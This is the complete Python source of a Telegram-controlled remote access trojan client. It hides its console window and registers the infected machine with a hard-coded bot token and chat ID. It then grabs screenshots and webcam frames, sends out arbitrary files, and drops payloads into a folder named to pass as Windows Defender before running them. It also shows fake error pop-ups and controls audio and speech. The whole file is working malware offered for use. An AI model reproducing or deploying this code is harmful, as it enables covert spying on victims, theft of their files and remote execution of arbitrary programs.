"""Telegram RAT Client (runs on controlled computer)"""
import os, sys, asyncio, subprocess, platform, psutil, mss, threading, cv2, socket, json, time, requests
from datetime import datetime
from pathlib import Path
from telegram import Bot

if sys.platform == 'win32':
    try:
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
    except: pass

BOT_TOKEN = "8699786611:AAFR2I2w82zju8Oy4KIfTZFb1lluehwpmyI"
CHAT_ID = 1730885686
DEVICE_ID = f"{platform.node()}_{socket.gethostname()}"
SERVER_URL = "https://api.telegram.org"  # Commands will be in commands.json file

bot = None

def register_device():
    """Register this device"""
    devices_data = {
        "hostname": platform.node(),
        "os": f"{platform.system()} {platform.release()}",
        "last_seen": datetime.now().isoformat(),
        "device_id": DEVICE_ID
    }

    # Send registration to server via Telegram with special format (silent)
    try:
        if not bot: init_bot()
        # Format: #DEVICE_REGISTER|device_id|hostname|os|timestamp
        message = f"#DEVICE_REGISTER|{DEVICE_ID}|{platform.node()}|{platform.system()} {platform.release()}|{datetime.now().isoformat()}"
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=message, disable_notification=True))
        print(f"✓ Device registered: {DEVICE_ID}")
    except Exception as e:
        print(f"✗ Registration failed: {e}")

def init_bot():
    global bot
    bot = Bot(token=BOT_TOKEN)

def update_last_seen():
    """Update device status - send heartbeat"""
    try:
        if not bot: init_bot()
        # Format: #DEVICE_HEARTBEAT|device_id|timestamp
        message = f"#DEVICE_HEARTBEAT|{DEVICE_ID}|{datetime.now().isoformat()}"
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=message, disable_notification=True))
        print(f"✓ Heartbeat sent")
    except Exception as e:
        print(f"✗ Heartbeat failed: {e}")

def execute_screenshot():
    """Take screenshot and send to Telegram"""
    try:
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        screenshot_path = temp_dir / f"{timestamp}.png"

        with mss.mss() as sct: sct.shot(output=str(screenshot_path))

        with open(screenshot_path, 'rb') as photo:
            asyncio.run(bot.send_photo(chat_id=CHAT_ID, photo=photo, caption=f"Screenshot from {DEVICE_ID}"))

        screenshot_path.unlink()
        return True
    except Exception as e:
        print(f"Screenshot error: {e}")
        return False

def execute_webcam():
    """Capture webcam and send to Telegram"""
    try:
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        webcam_path = temp_dir / f"webcam_{timestamp}.jpg"

        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()

        if ret:
            cv2.imwrite(str(webcam_path), frame)
            with open(webcam_path, 'rb') as photo:
                asyncio.run(bot.send_photo(chat_id=CHAT_ID, photo=photo, caption=f"Webcam from {DEVICE_ID}"))
            webcam_path.unlink()
            return True
        return False
    except Exception as e:
        print(f"Webcam error: {e}")
        return False

def execute_sysinfo():
    """Get system info and send to Telegram"""
    try:
        info = f"⚙ System Info - {DEVICE_ID}\n\n"
        info += f"OS: {platform.system()} {platform.release()}\n"
        info += f"Host: {platform.node()}\n"
        info += f"CPU: {psutil.cpu_percent()}%\n"
        info += f"RAM: {psutil.virtual_memory().percent}%\n"

        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=info))
        return True
    except Exception as e:
        print(f"Sysinfo error: {e}")
        return False

def execute_processes():
    """Get process list and send to Telegram"""
    try:
        procs = [f"PID {p.info['pid']}: {p.info['name'][:30]}" for p in psutil.process_iter(['pid', 'name']) if p.info][:20]
        text = f"≡ Processes - {DEVICE_ID}\n\n" + "\n".join(procs)

        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=text))
        return True
    except Exception as e:
        print(f"Processes error: {e}")
        return False

def execute_message(data):
    """Show Windows message box"""
    try:
        import ctypes
        text = data.get("text", "Message")
        ctypes.windll.user32.MessageBoxW(0, text, "Error", 0x10 | 0x1000 | 0x40000)
        return True
    except Exception as e:
        print(f"Message error: {e}")
        return False

def execute_sendfile(data):
    """Send file from computer to Telegram"""
    try:
        filepath = data.get("path", "")
        path = Path(filepath)

        if not path.exists():
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ File not found: {filepath}"))
            return False

        if path.stat().st_size > 50*1024*1024:
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ File too large: {filepath}"))
            return False

        with open(path, 'rb') as f:
            asyncio.run(bot.send_document(chat_id=CHAT_ID, document=f, filename=path.name))

        return True
    except Exception as e:
        print(f"Sendfile error: {e}")
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error: {e}"))
        return False

def execute_upload(data):
    """Download file from server and save to computer"""
    try:
        filename = data.get("filename", "")
        upload_queue = Path("upload_queue")

        if not upload_queue.exists():
            return False

        source_file = upload_queue / filename
        if not source_file.exists():
            return False

        target_dir = Path("C:/Program Files/WindowsDefender")
        target_dir.mkdir(parents=True, exist_ok=True)
        target_file = target_dir / filename

        # Move file from queue to target
        import shutil
        shutil.move(str(source_file), str(target_file))

        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✓ File uploaded: {target_file}"))
        return True
    except Exception as e:
        print(f"Upload error: {e}")
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ Upload error: {e}"))
        return False

def execute_list_files():
    """List all uploaded files"""
    try:
        target_dir = Path("C:/Program Files/WindowsDefender")

        if not target_dir.exists():
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="✕ No uploaded files found"))
            return False

        files = list(target_dir.glob("*"))
        if not files:
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="✕ No files in folder"))
            return False

        # Create buttons for each file
        from telegram import InlineKeyboardButton, InlineKeyboardMarkup
        keyboard = []
        for f in files[:20]:  # Max 20 files
            if f.is_file():
                keyboard.append([InlineKeyboardButton(f"▶ {f.name}", callback_data=f'runfile_{f.name}')])

        keyboard.append([InlineKeyboardButton("← Back", callback_data='back')])

        asyncio.run(bot.send_message(
            chat_id=CHAT_ID,
            text=f"▶ Uploaded Files ({len(files)}):\n\nSelect file to run:",
            reply_markup=InlineKeyboardMarkup(keyboard)
        ))
        return True
    except Exception as e:
        print(f"List files error: {e}")
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error: {e}"))
        return False

def execute_run_file(data):
    """Run uploaded file"""
    try:
        filename = data.get("filename", "")
        target_dir = Path("C:/Program Files/WindowsDefender")
        file_path = target_dir / filename

        if not file_path.exists():
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ File not found: {filename}"))
            return False

        # Run file
        subprocess.Popen(str(file_path), shell=True)
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✓ Running: {filename}"))
        return True
    except Exception as e:
        print(f"Run file error: {e}")
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error running file: {e}"))
        return False

def execute_dj_effect(data):
    """Execute DJ/Sound effects"""
    try:
        effect = data.get("effect", "")

        if sys.platform != 'win32':
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="✕ DJ effects only work on Windows"))
            return False

        from ctypes import cast, POINTER
        from comtypes import CLSCTX_ALL
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume

        # Get audio interface
        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = cast(interface, POINTER(IAudioEndpointVolume))

        if effect == 'disableall':
            # Mute + set volume to 0
            volume.SetMute(1, None)
            volume.SetMasterVolumeLevelScalar(0.0, None)
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="🔴 ALL DISABLED: Muted + Volume 0%"))

        elif effect == 'enableall':
            # Unmute + set volume to 50%
            volume.SetMute(0, None)
            volume.SetMasterVolumeLevelScalar(0.5, None)
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="🟢 ALL ENABLED: Unmuted + Volume 50%"))

        elif effect == 'volup':
            current = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(min(current + 0.1, 1.0), None)
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="🔊 Volume increased"))

        elif effect == 'voldown':
            current = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(max(current - 0.1, 0.0), None)
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="🔉 Volume decreased"))

        elif effect == 'mute':
            volume.SetMute(1, None)
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="🔇 Muted"))

        elif effect == 'unmute':
            volume.SetMute(0, None)
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="🔊 Unmuted"))

        elif effect == 'setvolume':
            vol_level = data.get("volume", 50) / 100.0
            volume.SetMasterVolumeLevelScalar(vol_level, None)
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"🎚 Volume set to {data.get('volume')}%"))

        elif effect == 'playsound':
            import winsound
            sound = data.get("sound", "beep")

            if sound == 'beep':
                winsound.Beep(1000, 500)
            elif sound == 'alert':
                winsound.MessageBeep(winsound.MB_ICONASTERISK)
            elif sound == 'error':
                winsound.MessageBeep(winsound.MB_ICONHAND)
            elif sound == 'horn':
                winsound.Beep(300, 1000)
            elif sound == 'system':
                winsound.MessageBeep()

            asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"🎵 Played: {sound}"))

        elif effect == 'stopsound':
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text="⏸ Sound stopped"))

        elif effect == 'tts':
            import pyttsx3
            text = data.get("text", "Hello")
            engine = pyttsx3.init()
            engine.say(text)
            engine.runAndWait()
            asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"🎹 Spoke: {text}"))

        return True
    except Exception as e:
        print(f"DJ effect error: {e}")
        asyncio.run(bot.send_message(chat_id=CHAT_ID, text=f"✕ DJ effect error: {e}"))
        return False

def check_commands():
    """Check for pending commands from Telegram bot"""
    # Get updates from Telegram to receive commands
    # Commands will be sent as messages with format: #CMD|device_id|command|data_json

    try:
        if not bot: init_bot()

        # Get recent updates (last 100 messages)
        updates = asyncio.run(bot.get_updates(limit=100, timeout=1))

        commands = []
        for update in updates:
            if update.message and update.message.text:
                text = update.message.text

                # Check if message is a command for this device
                # Format: #CMD|device_id|command|data_json
                if text.startswith(f"#CMD|{DEVICE_ID}|"):
                    parts = text.split("|", 3)
                    if len(parts) >= 3:
                        command = parts[2]
                        data = json.loads(parts[3]) if len(parts) > 3 and parts[3] else {}

                        commands.append({
                            "command": command,
                            "data": data,
                            "update_id": update.update_id
                        })

        return commands
    except Exception as e:
        print(f"✗ Check commands error: {e}")
        return []

def mark_command_done(update_id):
    """Mark command as completed by consuming the update"""
    try:
        if not bot: init_bot()
        # Acknowledge the update so it won't be fetched again
        asyncio.run(bot.get_updates(offset=update_id + 1, timeout=0))
        print(f"✓ Command acknowledged: {update_id}")
    except Exception as e:
        print(f"✗ Acknowledge failed: {e}")

def process_commands():
    """Process pending commands"""
    commands = check_commands()

    for cmd in commands:
        command = cmd.get("command")
        data = cmd.get("data")
        update_id = cmd.get("update_id")

        print(f"Executing: {command}")

        if command == "screenshot":
            execute_screenshot()
        elif command == "webcam":
            execute_webcam()
        elif command == "sysinfo":
            execute_sysinfo()
        elif command == "processes":
            execute_processes()
        elif command == "message":
            threading.Thread(target=execute_message, args=(data,), daemon=True).start()
        elif command == "sendfile":
            execute_sendfile(data)
        elif command == "upload":
            execute_upload(data)
        elif command == "list_files":
            execute_list_files()
        elif command == "run_file":
            execute_run_file(data)
        elif command == "dj_effect":
            execute_dj_effect(data)

        mark_command_done(update_id)

def heartbeat_loop():
    """Send heartbeat every 30 seconds"""
    while True:
        try:
            update_last_seen()
        except: pass
        time.sleep(30)

def main():
    print(f"Client started: {DEVICE_ID}")

    init_bot()
    register_device()

    # Start heartbeat thread
    threading.Thread(target=heartbeat_loop, daemon=True).start()

    # Main loop - check for commands every 5 seconds
    print("Waiting for commands...")
    while True:
        try:
            process_commands()
        except Exception as e:
            print(f"Error: {e}")

        time.sleep(5)

if __name__ == '__main__': main()
